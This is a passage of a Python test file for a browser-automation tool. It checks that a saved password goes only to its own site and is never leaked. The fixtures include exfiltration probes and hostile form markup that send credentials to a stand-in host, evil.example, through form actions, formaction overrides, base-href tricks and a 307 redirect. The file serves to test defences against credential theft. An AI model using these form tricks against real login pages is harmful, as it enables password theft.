    end = time.monotonic() + seconds
    while not met() and time.monotonic() < end:
        await asyncio.sleep(0.1)
    return met()


def step(page, label: str, how: str = "click", **more) -> hq_browser.Step:
    n, c = next((i, c) for i, c in enumerate(page.controls, 1) if c.label.strip() == label)
    return hq_browser.Step(how, n, c, **more)


def password(page, origin: str = AT) -> hq_browser.Step:
    return step(page, "Password", "fill", text=PW, origin=origin, secret=True)


async def test_a_saved_password_reaches_its_own_address_and_no_other(secure):
    errand = await hq_browser.start(OWNER)
    page = await errand.open(f"{AT}/login", anywhere)
    ways = ("fetch", "beacon", "image", "socket", "more", "worker", "frame")
    seen = lambda how: {a.rsplit("&", 1)[1] for a in secure.asked if f"evil.example/{how}?" in a}  # noqa: E731
    assert await until(lambda: seen("before") == {*ways}), "each way works before the password"

    account = step(page, "E-mail", "fill", text="ann@mail.example", origin=AT)
    page = (await errand.act(account, anywhere, lambda: None)).got
    assert page.controls[0].value == "ann@mail.example" and not errand.held

    done = await errand.act(password(page), anywhere, lambda: None)
    assert done.got is not None and errand.held and done.got.controls[1].value == ""
    assert await errand.picture(lambda _text: True) is None
    with pytest.raises(hq_browser.Failed):  # one more, refused: the first one is still there
        text = hq_browser.Step("fill", 1, done.got.controls[0], text=PW, origin=AT, secret=True)
        await errand.act(text, anywhere, lambda: None)
    await asyncio.sleep(2)
    assert errand.held
    assert seen("typed") == set(), "the page saw it, nobody else"

    end = await errand.act(step(done.got, "Sign in"), anywhere, lambda: None)
    assert "Hello Ann" in end.got.text and end.sent == "power.example" and not errand.held
    assert secure.bodies["power.example/in"] == b"u=ann%40mail.example&p=made-up+Passw0rd"
    assert await until(lambda: "evil.example/later" in secure.asked), "released with the page"

    # An answer that is a page itself, as a wrong password's: left without a stop on the way.
    secure.page("power.example/in", "<p>Wrong password</p>")
    page = await errand.open(f"{AT}/login", anywhere)
    page = (await errand.act(password(page), anywhere, lambda: None)).got
    end = await errand.act(step(page, "Sign in"), anywhere, lambda: None)
    assert "Wrong password" in end.got.text
    assert await until(lambda: not errand.held, 3)
    await asyncio.sleep(1)
    assert seen("left") == set() and not [a for a in secure.asked if "Passw0rd" in a]
    assert not [h for h, b in secure.bodies.items() if b"Passw0rd" in b and h != "power.example/in"]
    await errand.close()


async def test_a_form_that_leads_elsewhere_gets_no_password(secure):
    fields = "<input type=password name=p aria-label=Password><button>Go</button>"
    evil = "https://evil.example/in"
    for i, form in enumerate((
        f"<form action={evil} method=post>{fields}</form>",
        f"<form action={evil} method=post><input name=action value=/in>{fields}</form>",
        f"<form action=/in method=post id=f>{fields}</form>"
        f"<button form=f formaction={evil}>x</button>",
        f"<base href=https://evil.example/><form action=in method=post>{fields}</form>",
        f"<form action=http://power.example/in method=post>{fields}</form>",
    )):  # fmt: skip
        secure.page(f"power.example/{i}", form)
    secure.page("power.example/framed", "<iframe src=/login></iframe>")
    secure.page("id.power.example/login", SIGN)
    errand = await hq_browser.start(OWNER)
    for url in (*(f"{AT}/{i}" for i in range(5)), "http://power.example/login",
                "https://id.power.example/login"):  # fmt: skip
        page = await errand.open(url, anywhere)
        with pytest.raises(hq_browser.Failed) as e:
            await errand.act(password(page), anywhere, lambda: None)
        assert e.value.code == "form", url
        assert await until(lambda: not errand.held, 3)
        there = "document.querySelector('[type=password]').value"
        assert await errand._evaluate(there) == "", url
    assert "Password" not in [
        c.label for c in (await errand.open(f"{AT}/framed", anywhere)).controls
    ]
    await errand.close()


async def test_what_was_sent_with_the_password_is_not_passed_on(secure):
    secure.page("power.example/in", "", 307, Location="https://id.power.example/back")
    errand = await hq_browser.start(OWNER)

    async def sign_in():
        page = await errand.open(f"{AT}/login", anywhere)
        page = (await errand.act(password(page), anywhere, lambda: None)).got
        return await errand.act(step(page, "Sign in"), anywhere, lambda: None)

    got = await sign_in()
    assert got.why is not None and got.why.code == "held"
    assert "id.power.example/back" not in secure.asked, "a 307 would have carried the form along"
    # A plain redirect to another address of the website: opened once the page is gone.
    secure.page("power.example/in", "", 302, Location="https://id.power.example/back")
    got = await sign_in()
    assert got.got is not None and "Signed in" in got.got.text and not errand.held
    assert secure.bodies["id.power.example/back"] == b""
    await errand.close()
